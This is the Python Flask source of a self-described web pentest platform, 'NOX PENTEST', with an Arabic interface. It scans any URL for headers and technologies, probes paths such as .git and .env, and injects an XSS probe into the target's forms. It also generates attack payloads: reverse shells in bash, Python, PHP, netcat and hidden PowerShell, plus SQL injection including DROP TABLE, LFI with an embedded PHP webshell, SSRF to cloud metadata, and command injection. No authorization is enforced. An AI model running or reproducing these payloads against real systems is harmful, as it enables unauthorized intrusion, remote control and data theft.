#!/usr/bin/env python3
"""NOX PENTEST — web pentest platform."""
import json
import re
import time
from urllib.parse import urlparse, urljoin

import requests
from flask import Flask, request, Response, jsonify, send_from_directory

NOX_TG = "https://t.me/Grh_shr7"
app = Flask(__name__)
TIMEOUT = 8


@app.after_request
def cors(resp):
    resp.headers["Access-Control-Allow-Origin"] = "*"
    resp.headers["Access-Control-Allow-Headers"] = "Content-Type"
    resp.headers["Access-Control-Allow-Methods"] = "GET, POST, OPTIONS"
    return resp


# ==================== Health ====================
@app.route("/health")
def health():
    return jsonify({"ok": True, "tg": NOX_TG, "version": "1.0"})


# ==================== الهدف ====================
def _validate_target(url: str) -> tuple:
    if not url:
        return None, "url required"
    url = url.strip()
    if not url.startswith(("http://", "https://")):
        url = "https://" + url
    try:
        p = urlparse(url)
    except Exception:
        return None, "invalid url"
    if not p.netloc:
        return None, "invalid url"
    return url, None


# ==================== فحص الرؤوس ====================
@app.route("/api/headers", methods=["POST"])
def api_headers():
    data = request.get_json(force=True, silent=True) or {}
    url, err = _validate_target(data.get("url", ""))
    if err:
        return jsonify({"error": err}), 400

    try:
        r = requests.get(url, timeout=TIMEOUT, verify=False, allow_redirects=True)
    except requests.RequestException as e:
        return jsonify({"error": str(e)[:200]}), 502

    security_headers = [
        "Content-Security-Policy",
        "Strict-Transport-Security",
        "X-Frame-Options",
        "X-Content-Type-Options",
        "Referrer-Policy",
        "Permissions-Policy",
        "X-XSS-Protection",
        "Cross-Origin-Opener-Policy",
        "Cross-Origin-Resource-Policy",
    ]
    present = [h for h in security_headers if h in r.headers]
    missing = [h for h in security_headers if h not in r.headers]

    info = {
        "url": url,
        "status": r.status_code,
        "server": r.headers.get("Server", "?"),
        "powered_by": r.headers.get("X-Powered-By", "?"),
        "content_type": r.headers.get("Content-Type", "?"),
        "length": len(r.content),
    }
    return jsonify({
        "info": info,
        "present": present,
        "missing": missing,
        "score": round(len(present) / len(security_headers) * 100),
        "headers": dict(r.headers),
    })


# ==================== كشف التقنيات ====================
@app.route("/api/tech", methods=["POST"])
def api_tech():
    data = request.get_json(force=True, silent=True) or {}
    url, err = _validate_target(data.get("url", ""))
    if err:
        return jsonify({"error": err}), 400

    try:
        r = requests.get(url, timeout=TIMEOUT, verify=False, allow_redirects=True)
    except requests.RequestException as e:
        return jsonify({"error": str(e)[:200]}), 502

    body = r.text[:200000].lower()
    h = r.headers

    tech = {
        "server": h.get("Server", "?"),
        "language": "unknown",
        "framework": "unknown",
        "cms": "unknown",
        "js_libs": [],
        "cdn": "unknown",
    }

    # language
    if "x-powered-by" in {k.lower() for k in h.keys()}:
        pb = h.get("X-Powered-By", "").lower()
        if "php" in pb: tech["language"] = "PHP"
        elif "asp" in pb: tech["language"] = "ASP.NET"
        elif "express" in pb: tech["language"] = "Node.js"
    if "<%@" in body[:5000]: tech["language"] = "ASP.NET"
    if "wp-content" in body: tech["cms"] = "WordPress"
    if "drupal" in body: tech["cms"] = "Drupal"
    if "joomla" in body: tech["cms"] = "Joomla"
    if "shopify" in body: tech["cms"] = "Shopify"

    # frameworks
    if "laravel" in body or "laravel_session" in str(h): tech["framework"] = "Laravel"
    if "__next_data__" in body: tech["framework"] = "Next.js"
    if "react" in body: tech["js_libs"].append("React")
    if "vue" in body: tech["js_libs"].append("Vue")
    if "jquery" in body: tech["js_libs"].append("jQuery")
    if "bootstrap" in body: tech["js_libs"].append("Bootstrap")

    # cdn
    server = h.get("Server", "").lower()
    if "cloudflare" in server: tech["cdn"] = "Cloudflare"
    if "cloudfront" in str(h).lower(): tech["cdn"] = "CloudFront"
    if "akamai" in server: tech["cdn"] = "Akamai"
    if "nginx" in server: tech["cdn"] = tech["cdn"] if tech["cdn"] != "unknown" else "Nginx"

    return jsonify(tech)


# ==================== كشف المجلدات ====================
@app.route("/api/dirs", methods=["POST"])
def api_dirs():
    data = request.get_json(force=True, silent=True) or {}
    url, err = _validate_target(data.get("url", ""))
    if err:
        return jsonify({"error": err}), 400

    dirs = ["admin", "login", "backup", ".git", ".env", "config",
            "phpmyadmin", "wp-admin", "api", "uploads", "logs", "test",
            "dev", "robots.txt", "sitemap.xml", ".htaccess", "server-status"]
    base = url.rstrip("/") + "/"
    found = []

    for d in dirs:
        try:
            r = requests.get(urljoin(base, d), timeout=5, verify=False, allow_redirects=False)
            if r.status_code in (200, 301, 302, 403):
                found.append({"path": d, "status": r.status_code, "length": len(r.content)})
            time.sleep(0.05)
        except Exception:
            pass

    return jsonify({"found": found, "total": len(dirs)})


# ==================== كشف XSS ====================
@app.route("/api/xss", methods=["POST"])
def api_xss():
    data = request.get_json(force=True, silent=True) or {}
    url, err = _validate_target(data.get("url", ""))
    if err:
        return jsonify({"error": err}), 400

    from bs4 import BeautifulSoup
    try:
        r = requests.get(url, timeout=TIMEOUT, verify=False, allow_redirects=True)
    except requests.RequestException as e:
        return jsonify({"error": str(e)[:200]}), 502

    payload = "<script>alert(1)</script>"
    soup = BeautifulSoup(r.text, "html.parser")
    forms = soup.find_all("form")
    results = []

    for i, f in enumerate(forms):
        action = f.get("action") or ""
        method = (f.get("method") or "get").lower()
        inputs = f.find_all(["input", "textarea"])
        names = [x.get("name") for x in inputs if x.get("name")]

        if not names:
            continue

        test_data = {n: payload for n in names}
        try:
            if method == "post":
                rr = requests.post(urljoin(url, action), data=test_data,
                                   timeout=TIMEOUT, verify=False)
            else:
                rr = requests.get(urljoin(url, action), params=test_data,
                                  timeout=TIMEOUT, verify=False)

            vulnerable = payload in rr.text
            results.append({
                "form_index": i,
                "action": action or url,
                "method": method,
                "inputs": names,
                "vulnerable": vulnerable,
                "status": rr.status_code,
            })
        except requests.RequestException:
            pass

    return jsonify({"forms": results, "count": len(results), "payload": payload})


# ==================== توليد حمولات ====================
@app.route("/api/generate", methods=["POST"])
def api_generate():
    data = request.get_json(force=True, silent=True) or {}
    kind = data.get("kind", "")
    param = data.get("param", "127.0.0.1")

    payloads = {}

    if kind == "reverse_shell":
        ip = param or "127.0.0.1"
        port = data.get("port", 4444)
        payloads = {
            "bash": f"bash -i >& /dev/tcp/{ip}/{port} 0>&1",
            "python": f"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
            "php": f"php -r '$sock=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
            "nc": f"nc {ip} {port} -e /bin/sh",
            "powershell": f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$c=New-Object System.Net.Sockets.TCPClient('{ip}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()}}\"",
        }

    elif kind == "sql":
        payloads = {
            "auth_bypass": "' OR '1'='1' -- ",
            "auth_bypass2": "admin'--",
            "union": "' UNION SELECT NULL,NULL,NULL-- ",
            "time": "' OR SLEEP(5)-- ",
            "error": "' AND 1=CONVERT(int,@@version)-- ",
            "stacked": "'; DROP TABLE users;-- ",
            "blind": "' AND SUBSTRING(@@version,1,1)='5'-- ",
        }

    elif kind == "xss":
        payloads = {
            "basic": "<script>alert(1)</script>",
            "img": "<img src=x onerror=alert(1)>",
            "svg": "<svg onload=alert(1)>",
            "body": "<body onload=alert(1)>",
            "iframe": "<iframe src=javascript:alert(1)>",
            "input": "\" autofocus onfocus=alert(1) x=\"",
            "polyglot": "javascript:alert(1)//",
        }

    elif kind == "lfi":
        payloads = {
            "etc_passwd": "../../../../etc/passwd",
            "etc_passwd2": "....//....//....//etc/passwd",
            "proc": "/proc/self/environ",
            "php_filter": "php://filter/convert.base64-encode/resource=index.php",
            "data": "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+",
        }

    elif kind == "ssrf":
        payloads = {
            "localhost": "http://127.0.0.1:80/",
            "metadata": "http://169.254.169.254/latest/meta-data/",
            "file": "file:///etc/passwd",
            "gopher": "gopher://127.0.0.1:6379/_INFO",
            "dict": "dict://127.0.0.1:11211/stats",
        }

    elif kind == "rce":
        payloads = {
            "semicolon": "; id",
            "pipe": "| id",
            "backticks": "`id`",
            "and": "&& id",
            "or": "|| id",
            "newline": "%0a id",
        }

    elif kind == "nosql":
        payloads = {
            "auth": '{"$ne": null}',
            "auth2": '{"$gt": ""}',
            "regex": '{"$regex": ".*"}',
            "where": '{"$where": "this.password == this.password"}',
        }

    elif kind == "lfi_php":
        payloads = {
            "filter": "php://filter/convert.base64-encode/resource=index.php",
            "input": "php://input",
            "data": "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+",
        }

    return jsonify({
        "kind": kind,
        "param": param,
        "payloads": payloads,
        "count": len(payloads),
    })


# ==================== صفحة الفحص ====================
HTML = r"""<!doctype html>
<html lang="ar" dir="rtl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>NOX PENTEST</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{background:#06060c;color:#d4d4d8;font:14px/1.5 system-ui,Tahoma,sans-serif;padding:16px;min-height:100vh}
.w{max-width:900px;margin:0 auto}
h1{text-align:center;font-size:30px;font-weight:900;letter-spacing:6px;
   background:linear-gradient(110deg,#fff,#fecaca,#ef4444,#dc2626);
   background-size:200% auto;-webkit-background-clip:text;background-clip:text;
   color:transparent;animation:shine 4s linear infinite;margin-bottom:4px}
@keyframes shine{0%{background-position:0% center}100%{background-position:200% center}}
.sub{text-align:center;color:#8b95a5;font-size:12px;margin-bottom:20px}
.sub a{color:#ef4444;text-decoration:none;direction:ltr}
.card{background:#12090a;border:1px solid rgba(220,38,38,.2);border-radius:14px;
      padding:18px;margin-bottom:14px}
h2{font-size:15px;color:#fff;margin-bottom:12px;padding-bottom:10px;
   border-bottom:1px solid rgba(220,38,38,.2)}
label{display:block;color:#9ca3af;font-size:12px;margin-bottom:6px}
input,select{width:100%;padding:11px 14px;background:#1a0f10;color:#e4e4e7;
             border:1px solid #3a2020;border-radius:10px;font:inherit;font-size:14px;
             margin-bottom:10px}
input:focus,select:focus{outline:none;border-color:#dc2626}
button{padding:11px 20px;background:#dc2626;color:#fff;border:none;border-radius:10px;
       font:inherit;font-size:14px;font-weight:700;cursor:pointer;min-height:46px}
button:disabled{background:#2a1515;color:#6a3a3a;cursor:not-allowed}
button.gh{background:#16161f;border:1px solid #2a2a3a;color:#d4d4d8}
.r{display:flex;gap:8px;align-items:center;margin-bottom:10px}
.r input{flex:1;margin:0}
.result{background:#0a0a0a;border:1px solid #1a1a24;border-radius:10px;
        padding:12px;font:12px/1.6 'Courier New',monospace;direction:ltr;
        text-align:left;color:#d4d4d8;max-height:350px;overflow-y:auto;
        white-space:pre-wrap;word-break:break-all}
.result .ok{color:#4ade80}
.result .er{color:#ef4444}
.result .wn{color:#f59e0b}
.tabs{display:flex;gap:6px;margin-bottom:14px;flex-wrap:wrap}
.tab{padding:8px 16px;background:#16161f;color:#9ca3af;border:1px solid #2a2a3a;
     border-radius:8px;cursor:pointer;font-size:13px;font-weight:600}
.tab.on{background:#dc2626;color:#fff;border-color:#dc2626}
.panel{display:none}
.panel.on{display:block}
.tip{color:#6b7280;font-size:11px;margin-top:6px;font-style:italic}
.score{display:flex;align-items:center;gap:10px;margin:10px 0}
.score .bar{flex:1;height:10px;background:#1a1a24;border-radius:5px;overflow:hidden}
.score .bar i{display:block;height:100%;background:#dc2626;width:0}
.score .num{font-size:18px;font-weight:700;color:#dc2626}
</style>
</head>
<body>
<div class="w">

<h1>NOX PENTEST</h1>
<div class="sub"><a href="https://t.me/Grh_shr7" target="_blank">t.me/Grh_shr7</a></div>

<div class="tabs">
  <div class="tab on" data-t="headers">رؤوس الأمان</div>
  <div class="tab" data-t="tech">كشف التقنيات</div>
  <div class="tab" data-t="dirs">كشف المجلدات</div>
  <div class="tab" data-t="xss">فحص XSS</div>
  <div class="tab" data-t="generate">توليد حمولات</div>
</div>

<!-- Headers -->
<div class="panel on" id="p-headers">
  <div class="card">
    <h2>فحص رؤوس الأمان</h2>
    <label>URL الهدف</label>
    <div class="r">
      <input id="h-url" placeholder="https://example.com" autocomplete="off">
      <button onclick="scanHeaders()">فحص</button>
    </div>
    <div class="tip">افحص فقط موقعاً تملكه أو لديك إذن</div>
    <div id="h-result" class="result" style="display:none"></div>
  </div>
</div>

<!-- Tech -->
<div class="panel" id="p-tech">
  <div class="card">
    <h2>كشف التقنيات</h2>
    <div class="r">
      <input id="t-url" placeholder="https://example.com" autocomplete="off">
      <button onclick="scanTech()">فحص</button>
    </div>
    <div id="t-result" class="result" style="display:none"></div>
  </div>
</div>

<!-- Dirs -->
<div class="panel" id="p-dirs">
  <div class="card">
    <h2>كشف المجلدات المخفية</h2>
    <div class="r">
      <input id="d-url" placeholder="https://example.com" autocomplete="off">
      <button onclick="scanDirs()">فحص</button>
    </div>
    <div class="tip">يتحقق من 17 مساراً شائعاً</div>
    <div id="d-result" class="result" style="display:none"></div>
  </div>
</div>

<!-- XSS -->
<div class="panel" id="p-xss">
  <div class="card">
    <h2>فحص XSS</h2>
    <div class="r">
      <input id="x-url" placeholder="https://example.com" autocomplete="off">
      <button onclick="scanXss()">فحص</button>
    </div>
    <div class="tip">يبحث عن نماذج ويحقن <code>&lt;script&gt;alert(1)&lt;/script&gt;</code></div>
    <div id="x-result" class="result" style="display:none"></div>
  </div>
</div>

<!-- Generate -->
<div class="panel" id="p-generate">
  <div class="card">
    <h2>توليد حمولات</h2>
    <label>النوع</label>
    <select id="g-kind">
      <option value="reverse_shell">Reverse Shell</option>
      <option value="sql">SQL Injection</option>
      <option value="xss">XSS</option>
      <option value="lfi">LFI</option>
      <option value="ssrf">SSRF</option>
      <option value="rce">RCE</option>
      <option value="nosql">NoSQL</option>
    </select>
    <label>المعامل (IP للـ reverse shell، أو كلمة)</label>
    <div class="r">
      <input id="g-param" value="127.0.0.1">
      <input id="g-port" value="4444" style="max-width:100px">
      <button onclick="generate()">توليد</button>
    </div>
    <div id="g-result" class="result" style="display:none"></div>
  </div>
</div>

</div>

<script>
(function(){
  "use strict";
  const API = "/api";

  function tab(name){
    document.querySelectorAll(".tab").forEach(t=>t.classList.toggle("on", t.dataset.t===name));
    document.querySelectorAll(".panel").forEach(p=>p.classList.toggle("on", p.id==="p-"+name));
  }
  document.querySelectorAll(".tab").forEach(t=>t.addEventListener("click",()=>tab(t.dataset.t)));

  function log(el, text, cls){
    el.style.display="block";
    el.innerHTML += '<span class="'+(cls||"")+'">'+esc(text)+'</span>\n';
    el.scrollTop = el.scrollHeight;
  }
  function reset(el){ el.innerHTML=""; el.style.display="block"; }
  function esc(s){
    if(s==null) return "";
    let out="";
    for(let i=0;i<s.length;i++){
      const c=s.charAt(i);
      if(c==="&") out+="&amp;";
      else if(c==="<") out+="&lt;";
      else if(c===">") out+="&gt;";
      else out+=c;
    }
    return out;
  }

  async function api(path, body){
    try{
      const r = await fetch(API+path,{
        method:"POST",
        headers:{"Content-Type":"application/json"},
        body:JSON.stringify(body||{})
      });
      const j = await r.json();
      if(!r.ok) throw new Error(j.error||r.status);
      return j;
    }catch(e){
      throw new Error(e.message||"network");
    }
  }

  window.scanHeaders = async function(){
    const el = document.getElementById("h-result");
    const url = document.getElementById("h-url").value.trim();
    if(!url){ alert("أدخل URL"); return; }
    reset(el); log(el, "جاري الفحص...", "wn");
    try{
      const r = await api("/headers", {url});
      reset(el);
      log(el, "الهدف: "+r.info.url, "ok");
      log(el, "الحالة: "+r.info.status);
      log(el, "السيرفر: "+r.info.server);
      log(el, "النوع: "+r.info.content_type);
      log(el, "الحجم: "+r.info.length+" bytes");
      log(el, "");
      log(el, "النتيجة: "+r.score+"%", r.score>=70?"ok":r.score>=40?"wn":"er");
      log(el, "");
      log(el, "الرؤوس الموجودة:", "ok");
      r.present.forEach(h=>log(el, "  ✓ "+h, "ok"));
      log(el, "");
      log(el, "الرؤوس المفقودة:", "er");
      r.missing.forEach(h=>log(el, "  ✗ "+h, "er"));
    }catch(e){
      reset(el); log(el, "خطأ: "+e.message, "er");
    }
  };

  window.scanTech = async function(){
    const el = document.getElementById("t-result");
    const url = document.getElementById("t-url").value.trim();
    if(!url){ alert("أدخل URL"); return; }
    reset(el); log(el, "جاري الفحص...", "wn");
    try{
      const r = await api("/tech", {url});
      reset(el);
      log(el, "السيرفر: "+r.server, "ok");
      log(el, "اللغة: "+r.language, "ok");
      log(el, "الإطار: "+r.framework, "ok");
      log(el, "CMS: "+r.cms, "ok");
      log(el, "CDN: "+r.cdn, "ok");
      log(el, "JS: "+(r.js_libs.length?r.js_libs.join(", "):"لا شيء"));
    }catch(e){
      reset(el); log(el, "خطأ: "+e.message, "er");
    }
  };

  window.scanDirs = async function(){
    const el = document.getElementById("d-result");
    const url = document.getElementById("d-url").value.trim();
    if(!url){ alert("أدخل URL"); return; }
    reset(el); log(el, "جاري الفحص (17 مساراً)...", "wn");
    try{
      const r = await api("/dirs", {url});
      reset(el);
      if(!r.found.length){ log(el, "لا مسارات مكشوفة", "ok"); return; }
      log(el, "المسارات المكشوفة:", "wn");
      r.found.forEach(f=>{
        log(el, "  ["+f.status+"] /"+f.path+"  ("+f.length+" bytes)", "ok");
      });
    }catch(e){
      reset(el); log(el, "خطأ: "+e.message, "er");
    }
  };

  window.scanXss = async function(){
    const el = document.getElementById("x-result");
    const url = document.getElementById("x-url").value.trim();
    if(!url){ alert("أدخل URL"); return; }
    reset(el); log(el, "جاري الفحص...", "wn");
    try{
      const r = await api("/xss", {url});
      reset(el);
      log(el, "النماذج: "+r.count);
      if(!r.forms.length){ log(el, "لا نماذج", "wn"); return; }
      r.forms.forEach(f=>{
        const st = f.vulnerable ? "مصاب" : "سليم";
        log(el, "  نموذج #"+f.form_index+" — "+f.method.toUpperCase()+" "+f.action+" — "+st,
            f.vulnerable?"er":"ok");
        log(el, "    الحقول: "+f.inputs.join(", "));
      });
    }catch(e){
      reset(el); log(el, "خطأ: "+e.message, "er");
    }
  };

  window.generate = async function(){
    const el = document.getElementById("g-result");
    const kind = document.getElementById("g-kind").value;
    const param = document.getElementById("g-param").value.trim();
    const port = document.getElementById("g-port").value.trim();
    reset(el); log(el, "جاري التوليد...", "wn");
    try{
      const r = await api("/generate", {kind, param, port: parseInt(port)||4444});
      reset(el);
      log(el, "النوع: "+r.kind, "ok");
      log(el, "عدد الحمولات: "+r.count, "ok");
      log(el, "");
      Object.keys(r.payloads).forEach(k=>{
        log(el, "─── "+k+" ───", "wn");
        log(el, r.payloads[k], "ok");
        log(el, "");
      });
    }catch(e){
      reset(el); log(el, "خطأ: "+e.message, "er");
    }
  };
})();
</script>
</body>
</html>"""


@app.route("/")
def index():
    return Response(HTML, content_type="text/html; charset=utf-8")


application = app